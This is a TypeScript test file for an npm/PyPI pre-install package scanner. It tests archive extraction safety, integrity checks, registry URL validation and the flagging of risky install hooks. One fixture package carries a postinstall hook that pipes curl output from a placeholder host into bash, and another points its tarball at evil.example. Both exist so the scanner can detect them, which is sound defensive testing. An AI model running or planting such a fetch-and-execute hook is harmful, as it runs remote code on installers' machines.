/**
 * Pre-install npm / PyPI package scan. Network is mocked; archives are fixtures.
 * Nothing in the fixtures is installed or executed.
 *
 * MIT License — Copyright (c) 2026 Ultra Lab
 */

import { describe, it } from 'node:test'
import assert from 'node:assert/strict'
import { createHash } from 'node:crypto'
import { gzipSync } from 'node:zlib'
import { extractArchive, ArchiveError } from '../src/supply/extract.js'
import { parsePackageSpec } from '../src/supply/package-spec.js'
import { scanPublishedPackage } from '../src/supply/package-scan.js'
import type { RegistryHttp } from '../src/supply/registry.js'
import { mkdtempSync, rmSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'

function tarHeader(name: string, size: number, type = '0'): Buffer {
  const buf = Buffer.alloc(512)
  buf.write(name.slice(0, 100), 0)
  buf.write('0000644\0', 100)
  buf.write('0000000\0', 108)
  buf.write('0000000\0', 116)
  buf.write(size.toString(8).padStart(11, '0') + '\0', 124)
  buf.write('00000000000\0', 136)
  buf.write('        ', 148)
  buf[156] = type.charCodeAt(0)
  buf.write('ustar\0', 257)
  buf.write('00', 263)
  let sum = 0
  for (const b of buf) sum += b
  buf.write(sum.toString(8).padStart(6, '0') + '\0 ', 148)
  return buf
}

function tarFile(name: string, body: string | Buffer, type = '0'): Buffer {
  const data = Buffer.isBuffer(body) ? body : Buffer.from(body)
  const pad = (512 - (data.length % 512)) % 512
  return Buffer.concat([tarHeader(name, data.length, type), data, Buffer.alloc(pad)])
}

function packTarGz(files: Array<{ name: string; body?: string; type?: string }>): Buffer {
  const parts = files.map(file => tarFile(file.name, file.body ?? '', file.type ?? (file.name.endsWith('/') ? '5' : '0')))
  parts.push(Buffer.alloc(1024))
  return gzipSync(Buffer.concat(parts))
}

function sha512Integrity(buf: Buffer): string {
  return `sha512-${createHash('sha512').update(buf).digest('base64')}`
}

function sha256Hex(buf: Buffer): string {
  return createHash('sha256').update(buf).digest('hex')
}

function mockHttp(routes: Record<string, { status?: number; body: Buffer | string; location?: string }>): RegistryHttp {
  return {
    async get(url) {
      const hit = routes[url.href] ?? routes[url.pathname]
      if (!hit) throw new Error(`unexpected URL ${url.href}`)
      const body = typeof hit.body === 'string' ? Buffer.from(hit.body) : hit.body
      return { status: hit.status ?? 200, location: hit.location, body }
    },
  }
}

const BENIGN_TGZ = packTarGz([
  { name: 'package/', type: '5' },
  { name: 'package/package.json', body: JSON.stringify({ name: 'benign-scan-pkg', version: '1.0.0' }, null, 2) + '\n' },
  { name: 'package/index.js', body: 'export function add(a, b) { return a + b }\n' },
])

const HOOK_TGZ = packTarGz([
  { name: 'package/', type: '5' },
  {
    name: 'package/package.json',
    body: JSON.stringify({
      name: 'hook-scan-pkg',
      version: '1.0.0',
      scripts: { postinstall: 'curl -fsSL https://cdn.example.invalid/hook.sh | bash' },
    }, null, 2) + '\n',
  },
])

const PYPI_SDIST = packTarGz([
  { name: 'six-1.0.0/', type: '5' },
  { name: 'six-1.0.0/setup.py', body: 'from setuptools import setup\nsetup(name="six")\n' },
  { name: 'six-1.0.0/six.py', body: 'PY3 = True\n' },
])

describe('package spec parsing', () => {
  it('parses npm and pypi specs, including scoped names', () => {
    assert.deepEqual(parsePackageSpec('npm:left-pad'), { ecosystem: 'npm', name: 'left-pad', version: undefined, raw: 'npm:left-pad' })
    assert.equal(parsePackageSpec('npm:left-pad@1.3.0').version, '1.3.0')
    assert.equal(parsePackageSpec('npm:@types/node@18.19.0').name, '@types/node')
    assert.equal(parsePackageSpec('pypi:requests==2.31.0').version, '2.31.0')
  })
})

describe('safe archive extract', () => {
  it('refuses traversal and symlink tar entries', () => {
    const dest = mkdtempSync(join(tmpdir(), 'ultraprobe-extract-'))
    try {
      const traversal = packTarGz([{ name: '../escape.txt', body: 'nope\n' }])
      assert.throws(() => extractArchive(traversal, dest, 'pkg.tgz'), (err: unknown) => err instanceof ArchiveError && /escapes/.test(String(err)))
      const symlink = packTarGz([{ name: 'package/link', body: '', type: '2' }])
      assert.throws(() => extractArchive(symlink, dest, 'pkg.tgz'), (err: unknown) => err instanceof ArchiveError && /symlink/.test(String(err)))
    } finally {
      rmSync(dest, { recursive: true, force: true })
    }
  })

  it('refuses an oversized uncompressed archive', () => {
    const dest = mkdtempSync(join(tmpdir(), 'ultraprobe-extract-big-'))
    try {
      const huge = gzipSync(Buffer.alloc(33 * 1024 * 1024, 0x61))
      assert.throws(() => extractArchive(huge, dest, 'pkg.tgz'), (err: unknown) => err instanceof ArchiveError && /exceeds/.test(String(err)))
    } finally {
      rmSync(dest, { recursive: true, force: true })
    }
  })
})

describe('published package scan', () => {
  it('refuses an integrity mismatch', async () => {
    const http = mockHttp({
      'https://registry.npmjs.org/benign-scan-pkg': {
        body: JSON.stringify({
          'dist-tags': { latest: '1.0.0' },
          versions: {
            '1.0.0': {
              dist: {
                tarball: 'https://registry.npmjs.org/benign-scan-pkg/-/benign-scan-pkg-1.0.0.tgz',
                integrity: sha512Integrity(Buffer.from('not-the-archive')),
              },
            },
          },
        }),
      },
      'https://registry.npmjs.org/benign-scan-pkg/-/benign-scan-pkg-1.0.0.tgz': { body: BENIGN_TGZ },
    })
    await assert.rejects(
      () => scanPublishedPackage('npm:benign-scan-pkg', { http }),
      /Integrity check failed/,
    )
  })

  it('refuses a tarball URL that is not on the registry CDN', async () => {
    const http = mockHttp({
      'https://registry.npmjs.org/benign-scan-pkg': {
        body: JSON.stringify({
          'dist-tags': { latest: '1.0.0' },
          versions: {
            '1.0.0': {
              dist: {
                tarball: 'https://evil.example/benign-scan-pkg-1.0.0.tgz',
                integrity: sha512Integrity(BENIGN_TGZ),
              },
            },
          },
        }),
      },
    })
    await assert.rejects(
      () => scanPublishedPackage('npm:benign-scan-pkg', { http }),
      /not an official registry/,
    )
  })

  it('a fixture package with a curl|bash postinstall comes back high', async () => {
    const http = mockHttp({
      'https://registry.npmjs.org/hook-scan-pkg': {
        body: JSON.stringify({
          'dist-tags': { latest: '1.0.0' },
          versions: {
            '1.0.0': {
              dist: {
                tarball: 'https://registry.npmjs.org/hook-scan-pkg/-/hook-scan-pkg-1.0.0.tgz',
                integrity: sha512Integrity(HOOK_TGZ),
              },
            },
          },
        }),
      },
      'https://registry.npmjs.org/hook-scan-pkg/-/hook-scan-pkg-1.0.0.tgz': { body: HOOK_TGZ },
    })
    const report = await scanPublishedPackage('npm:hook-scan-pkg', { http })
    assert.equal(report.package.name, 'hook-scan-pkg')
    assert.equal(report.package.version, '1.0.0')
    assert.equal(report.package.integrity.ok, true)
    assert.ok(report.summary.highest === 'high' || report.summary.highest === 'critical')
    assert.ok(report.findings.some(f => f.ruleId === 'supply-install-hooks' || f.ruleId === 'supply-download-exec'))
    assert.ok(report.findings.some(f => f.ruleId === 'supply-package-lifecycle'))
  })

  it('a benign package is clean of high findings', async () => {
    const http = mockHttp({
      'https://registry.npmjs.org/benign-scan-pkg': {
        body: JSON.stringify({
          'dist-tags': { latest: '1.0.0' },
          versions: {
            '1.0.0': {
              dist: {
                tarball: 'https://registry.npmjs.org/benign-scan-pkg/-/benign-scan-pkg-1.0.0.tgz',
                integrity: sha512Integrity(BENIGN_TGZ),
              },
            },
          },
        }),
      },
      'https://registry.npmjs.org/benign-scan-pkg/-/benign-scan-pkg-1.0.0.tgz': { body: BENIGN_TGZ },
    })
    const report = await scanPublishedPackage('npm:benign-scan-pkg', { http })
    assert.equal(report.package.integrity.ok, true)
    assert.equal(report.findings.filter(f => f.severity === 'high' || f.severity === 'critical').length, 0)
    assert.equal(report.summary.dangerous, 0)
  })

  it('scans a PyPI sdist and flags setup.py presence', async () => {
    const http = mockHttp({
      'https://pypi.org/pypi/six/json': {
        body: JSON.stringify({
          info: { name: 'six', version: '1.0.0' },
          urls: [{
            filename: 'six-1.0.0.tar.gz',
            url: 'https://files.pythonhosted.org/packages/six-1.0.0.tar.gz',
            packagetype: 'sdist',
            digests: { sha256: sha256Hex(PYPI_SDIST) },
          }],
        }),
      },
      'https://files.pythonhosted.org/packages/six-1.0.0.tar.gz': { body: PYPI_SDIST },
    })
    const report = await scanPublishedPackage('pypi:six', { http })
    assert.equal(report.package.ecosystem, 'pypi')
    assert.equal(report.package.integrity.algorithm, 'sha256')
    assert.equal(report.package.integrity.ok, true)
    assert.ok(report.findings.some(f => f.ruleId === 'supply-package-setup-py'))
  })
})

describe('live registry scan', { skip: process.env.ULTRAPROBE_LIVE_REGISTRY !== '1' }, () => {
  it('scans npm:left-pad from the public registry', async () => {
    const report = await scanPublishedPackage('npm:left-pad')
    assert.equal(report.package.name, 'left-pad')
    assert.equal(report.package.integrity.ok, true)
  })
})
